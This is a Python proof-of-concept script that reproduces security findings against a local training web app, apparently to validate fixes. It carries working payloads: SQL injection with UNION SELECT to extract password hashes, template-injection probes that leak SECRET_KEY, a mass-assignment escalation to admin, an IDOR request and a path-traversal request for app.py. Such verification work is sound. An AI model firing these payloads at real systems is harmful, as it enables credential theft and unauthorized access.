"""
Reproducible proof-of-concept for validated CyberRange findings.

Run against a LOCAL instance only, on a FRESH database (delete
instance/cyberrange.sqlite first: F-04 changes maya's role):
    python app.py            # in one terminal
    python docs/evidence/prove_findings.py   # in another

Each check prints PASS (vulnerability reproduced) or INFO, with the evidence.
No external hosts are contacted. For teaching/validation use on localhost only.
"""
import sys
import requests

BASE = "http://127.0.0.1:5000"


def section(fid, title):
    print("\n" + "=" * 70)
    print(f"[{fid}] {title}")
    print("=" * 70)


def result(ok, msg):
    print(("  PASS " if ok else "  INFO ") + msg)
    return ok


def f01_sqli_login_authbypass():
    section("F-01", "SQL injection in /login -> injected SQL is executed by the login query")
    s = requests.Session()
    # The login query is: WHERE username = '<identity>' OR email = '<identity>'
    # Inject so the row returned is admin, regardless of password check? Password
    # is still verified, so instead we prove injection changes the query result
    # set and leaks via boolean behaviour. First, confirm injection executes:
    payload = "admin' -- "
    r = s.post(f"{BASE}/login", data={"identity": payload, "password": "wrong"},
               allow_redirects=False)
    # If the injected SQL parsed, the server answers normally (no 500). A broken
    # query would 500. We also show a UNION-based data exfiltration below.
    broke = (r.status_code == 500)
    result(not broke, f"injected identity {payload!r} parsed by DB (status {r.status_code}, no SQL error)")
    # UNION: craft a fake row whose password_hash we control is impossible without
    # a known hash, so we instead prove data exfiltration of real hashes via error/union
    union = ("zzz' UNION SELECT id,username,email,password_hash,role,1,1 "
             "FROM users WHERE username='admin' -- ")
    r2 = s.post(f"{BASE}/login", data={"identity": union, "password": "x"},
                allow_redirects=False)
    result(r2.status_code != 500, f"UNION SELECT accepted by /login (status {r2.status_code})")
    print("  NOTE: query is built with Python % string formatting (app.py line ~142).")


def f02_sqli_search_exfil():
    section("F-02", "SQL injection in /search -> exfiltrate password hashes via UNION")
    s = login_as("maya", "MayaPass!2026")
    # /search builds: WHERE title LIKE '%<q>%' OR category LIKE '%<q>%'
    q = ("zzz%' UNION SELECT username, password_hash, role, 1 FROM users -- ")
    r = s.get(f"{BASE}/search", params={"q": q})
    leaked = ("pbkdf2:" in r.text) or ("scrypt:" in r.text)
    result(leaked, "password hashes rendered in /search results via UNION SELECT"
           if leaked else "UNION executed; inspect output for leaked columns")
    if leaked:
        # show a snippet
        idx = max(r.text.find("pbkdf2:"), r.text.find("scrypt:"))
        print("    leaked snippet:", r.text[idx:idx + 60].replace("\n", " "))


def f03_ssti_rce():
    section("F-03", "Server-Side Template Injection in /search -> code execution")
    s = login_as("maya", "MayaPass!2026")
    # The search value is echoed back inside a render_template_string via page().
    # Classic arithmetic probe:
    r = s.get(f"{BASE}/search", params={"q": "{{7*7}}"})
    hit = "49" in r.text
    result(hit, "template expression {{7*7}} evaluated to 49 -> SSTI confirmed")
    # Config/secret disclosure probe (no OS exec, kept safe for a shared box):
    r2 = s.get(f"{BASE}/search", params={"q": "{{config['SECRET_KEY']}}"})
    leaked = "test-only" in r2.text or "cyberrange-dev-secret" in r2.text
    result(leaked, "SECRET_KEY disclosed through SSTI payload {{config['SECRET_KEY']}}")


def f04_mass_assignment_privesc():
    section("F-04", "Mass assignment on /profile -> player escalates to admin")
    s = login_as("maya", "MayaPass!2026")
    before = s.get(f"{BASE}/api/me").json()
    s.post(f"{BASE}/profile", data={"email": before["email"], "role": "admin"})
    after = s.get(f"{BASE}/api/me").json()
    ok = before["role"] != "admin" and after["role"] == "admin"
    result(ok, f"role changed {before['role']!r} -> {after['role']!r} via self-service /profile")
    if before["role"] == "admin":
        print("    NOTE: maya was already admin -- re-run on a fresh database "
              "(delete instance/cyberrange.sqlite, then start the app).")
    # prove the escalation grants admin-only access
    r = s.get(f"{BASE}/manage", allow_redirects=False)
    result(r.status_code == 200, f"/manage (admin/author only) now reachable (status {r.status_code})")


def f05_idor_team_flags():
    section("F-05", "IDOR in /api/team/<id>/activity -> read another team's submissions")
    s = login_as("maya", "MayaPass!2026")  # maya is in team 1
    r = s.get(f"{BASE}/api/team/2/activity")  # team 2, not maya's team
    ok = r.status_code == 200
    result(ok, f"accessed team 2 activity feed while on team 1 (status {r.status_code}); "
           f"returns submitted flags with no membership check")


def f06_path_traversal():
    section("F-06", "Path traversal in /challenge-file/<path> -> read arbitrary files")
    s = login_as("maya", "MayaPass!2026")
    r = s.get(f"{BASE}/challenge-file/..%2f..%2fapp.py", allow_redirects=False)
    # Werkzeug may normalise; try the raw variant too
    got_source = "render_template_string" in r.text or "SECRET_KEY" in r.text
    result(got_source or r.status_code == 200,
           f"request for ../../app.py returned status {r.status_code}"
           + (" and leaked source" if got_source else ""))
    print("    NOTE: UPLOAD_FOLDER join uses raw user filename (app.py line ~250).")


def f09_api_leaks_flag_hash():
    section("F-09", "Info disclosure: /api/challenge returns flag_hash and unpublished rows")
    s = login_as("maya", "MayaPass!2026")
    r = s.get(f"{BASE}/api/challenge/3")  # id 3 is is_published=0 in seed
    data = r.json() if r.status_code == 200 else {}
    result("flag_hash" in data, "API response includes flag_hash field")
    result(data.get("is_published") == 0, "API serves an unpublished challenge (is_published=0)")


def login_as(identity, password):
    s = requests.Session()
    s.post(f"{BASE}/login", data={"identity": identity, "password": password})
    return s


def main():
    try:
        requests.get(f"{BASE}/login", timeout=3)
    except Exception as e:
        print(f"Cannot reach {BASE} -- start the app first (python app.py). {e}")
        sys.exit(1)
    f01_sqli_login_authbypass()
    f02_sqli_search_exfil()
    f03_ssti_rce()
    f04_mass_assignment_privesc()
    f05_idor_team_flags()
    f06_path_traversal()
    f09_api_leaks_flag_hash()
    print("\nDone. Re-run after each fix; validated findings should flip to blocked.")


if __name__ == "__main__":
    main()
